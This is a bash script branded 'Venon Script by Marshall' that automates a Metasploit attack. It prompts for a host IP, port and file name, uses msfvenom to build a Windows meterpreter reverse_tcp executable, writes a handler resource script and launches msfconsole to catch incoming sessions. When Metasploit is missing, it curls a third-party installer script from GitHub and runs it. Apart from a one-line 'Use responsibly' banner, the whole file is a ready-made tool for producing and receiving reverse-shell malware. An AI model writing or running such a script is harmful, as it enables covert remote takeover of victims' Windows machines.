#!/bin/bash
# ===============================
# Venon Script by Marshall
# ===============================

# Colors
Red='\033[0;31m'
Green='\033[0;32m'
Yellow='\033[1;33m'
Blue='\033[0;34m'
Purple='\033[0;35m'
Cyan='\033[0;36m'
White='\033[1;37m'
NC='\033[0m' # No Color (reset)

clear   # clears screen
sleep 1

# Banner
echo -e "${Yellow}       [+]===================================>"
sleep 0.5
echo -e " "
echo -e "${Cyan}           __     _______ _   _  ___  __  __ "
sleep 0.5
echo -e "           \\ \\   / / ____| \\ | |/ _ \\|  \\/  | "
sleep 0.5
echo -e "            \\ \\ / /|  _| |  \\| | | | | |\\/| |"
sleep 0.5
echo -e "             \\ V / | |___| |\\  | |_| | |  | | "
echo -e "              \\_/  |_____|_| \\_|\\___/|_|  |_| ${NC}"
echo
sleep 0.5
echo -e "                   ${Green}By Marshall ${NC}"
sleep 0.5
echo -e "${Yellow}       [+]===================================>"
echo -e ""
echo -e "${Blue}[+] https://t.me/Marshlyte ${NC}"
echo -e "${Purple}[+] Use responsibly ${NC}"
sleep 1

# ===============================
# Check if Metasploit is installed
# ===============================

if command -v msfconsole >/dev/null 2>&1; then
    echo "✅ Metasploit is already installed."
    sleep 1
    echo " "
    echo -e "${Green}[+] Configure the meterpreter ${NC}"

    # User input
    read -p "Enter host IP (LHOST): " lhost
    read -p "Enter listening port (LPORT): " lport
    read -p "Give name to your payload (eg: payload.exe): " payload_name

    echo -e "${Green}[+] Generating payload...${NC}"
    msfvenom -p windows/meterpreter/reverse_tcp LHOST=$lhost LPORT=$lport -f exe -o $payload_name

    if [ $? -eq 0 ]; then
        echo -e "${Green}[+] Payload generated successfully: ${payload_name}${NC}"
    else
        echo -e "${Red}[-] Error generating payload.${NC}"
        exit 1
    fi

    # Generate resource script
    rcfile="handler.rc"
    echo "use exploit/multi/handler" > $rcfile
    echo "set payload windows/meterpreter/reverse_tcp" >> $rcfile
    echo "set LHOST $lhost" >> $rcfile
    echo "set LPORT $lport" >> $rcfile
    echo "set ExitOnSession false" >> $rcfile
    echo "exploit -j" >> $rcfile

    echo -e "${Green}[+] Launching payload with Metasploit multi/handler...${NC}"
    msfconsole -r $rcfile

else
    echo "⚠️ Metasploit is not installed yet."
    echo
    echo -n "Do you want to install it? (y/N): "
    read choice

    case "$choice" in
        y|Y)
            echo "Installing Metasploit..."
            curl -LO https://raw.githubusercontent.com/gushmazuko/metasploit_in_termux/master/metasploit.sh
            chmod +x metasploit.sh
            ./metasploit.sh
            ;;
        n|N|"")
            echo "❌ Exiting without installing."
            exit 0
            ;;
        *)
            echo "Invalid choice. Exiting."
            exit 1
            ;;
    esac
fi
